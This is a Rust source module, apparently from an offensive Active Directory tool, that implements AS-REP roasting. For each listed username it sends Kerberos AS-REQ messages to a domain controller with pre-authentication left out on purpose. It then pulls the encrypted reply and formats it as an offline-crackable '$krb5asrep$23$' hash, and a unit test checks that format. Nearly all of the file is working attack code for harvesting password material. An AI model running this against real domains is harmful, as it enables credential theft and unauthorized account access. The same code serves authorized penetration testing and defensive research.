#![allow(clippy::field_reassign_with_default, clippy::vec_init_then_push)]
use super::*;

//
// AS-REP Roasting (no creds required)
//

/// Perform AS-REP roasting for a list of target usernames.
pub async fn asrep_roast(
    dc: &str,
    port: u16,
    domain: &str,
    users: &[&str],
) -> Vec<Result<AsRepHash>> {
    let mut results = Vec::new();
    for username in users {
        results.push(request_asrep(dc, port, domain, username).await);
    }
    results
}

async fn request_asrep(dc: &str, port: u16, domain: &str, username: &str) -> Result<AsRepHash> {
    let realm = domain.to_uppercase();
    let mut rng = rand::thread_rng();
    let nonce: u32 = rng.gen();

    let mut req_body = KdcReqBody::default();
    req_body.realm = Realm::from(realm.as_str());
    req_body.nonce = nonce;
    req_body.cname = Some(PrincipalName {
        name_type: NT_PRINCIPAL,
        name_string: vec![KerberosString::from(username)],
    });
    req_body.sname = Some(PrincipalName {
        name_type: NT_SRV_INST,
        name_string: vec![
            KerberosString::from("krbtgt"),
            KerberosString::from(realm.as_str()),
        ],
    });
    req_body.till = KerberosTime::from(chrono::Utc::now() + chrono::Duration::days(1));
    let mut etypes: SequenceOf<i32> = SequenceOf::default();
    etypes.push(RC4_HMAC);
    etypes.push(AES128_CTS_HMAC_SHA1_96);
    etypes.push(AES256_CTS_HMAC_SHA1_96);
    req_body.etypes = etypes;

    let as_req = AsReq {
        pvno: 5,
        msg_type: 10,
        padata: None, // no padata = exploits DONT_REQUIRE_PREAUTH
        req_body,
    };

    let req_bytes = AsReq::build(&as_req);
    let raw_response = send_kerberos_tcp(dc, port, &req_bytes).await?;

    match <AsRep as Asn1Object>::parse(&raw_response) {
        Ok((_, as_rep)) => {
            let hash = format_asrep_hash(username, &realm, &as_rep.enc_part)?;
            Ok(AsRepHash {
                username: username.to_string(),
                domain: realm,
                hash,
            })
        }
        Err(_) => Err(anyhow!(
            "No AS-REP hash for '{}' - requires pre-auth or account not found",
            username
        )),
    }
}

fn format_asrep_hash(username: &str, realm: &str, enc: &EncryptedData) -> Result<String> {
    if enc.etype != RC4_HMAC || enc.cipher.len() <= 16 {
        return Err(anyhow!(
            "AS-REP etype {} is unsupported or truncated; no hash exported",
            enc.etype
        ));
    }
    let (checksum, body) = enc.cipher.split_at(16);
    Ok(format!(
        "$krb5asrep$23${username}@{realm}:{}${}",
        hex::encode(checksum),
        hex::encode(body)
    ))
}

#[cfg(test)]
mod hash_format_tests {
    use super::*;

    #[test]
    fn rc4_asrep_hash_has_expected_fields_and_aes_is_not_mislabeled() {
        let mut enc = EncryptedData {
            etype: RC4_HMAC,
            kvno: None,
            cipher: (0u8..20).collect(),
        };
        assert_eq!(
            format_asrep_hash("alice", "EXAMPLE.COM", &enc).unwrap(),
            "$krb5asrep$23$alice@EXAMPLE.COM:000102030405060708090a0b0c0d0e0f$10111213"
        );
        enc.etype = AES256_CTS_HMAC_SHA1_96;
        assert!(format_asrep_hash("alice", "EXAMPLE.COM", &enc).is_err());
    }
}
